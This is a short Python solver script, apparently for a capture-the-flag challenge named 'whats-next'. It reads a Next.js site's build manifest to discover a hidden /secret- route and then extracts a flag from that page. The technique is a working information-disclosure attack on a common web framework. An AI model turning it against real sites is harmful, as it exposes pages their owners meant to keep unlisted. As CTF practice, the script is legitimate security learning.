"""whats-next solver: find the random /secret-XXXX page via the Next.js build manifest.

Usage: python3 -I whats-next-solve.py http://HOST:PORT
"""
import re
import sys
import urllib.request


def get(url: str) -> str:
    with urllib.request.urlopen(url, timeout=15) as r:
        return r.read().decode("utf-8", "replace")


def main() -> None:
    base = sys.argv[1].rstrip("/")
    index = get(base + "/")
    m = re.search(r"/_next/static/([^/\"]+)/_buildManifest\.js", index)
    if m:
        manifest = get(f"{base}/_next/static/{m.group(1)}/_buildManifest.js")
    else:
        build_id = re.search(r'"buildId":"([^"]+)"', index).group(1)
        manifest = get(f"{base}/_next/static/{build_id}/_buildManifest.js")
    page = re.search(r"/secret-[A-Za-z0-9]{32}", manifest).group(0)
    print("secret page:", page)
    html = get(base + page)
    flag = re.search(r"Alpaca\{[^}]*\}", html)
    print(flag.group(0) if flag else html[:2000])


if __name__ == "__main__":
    main()
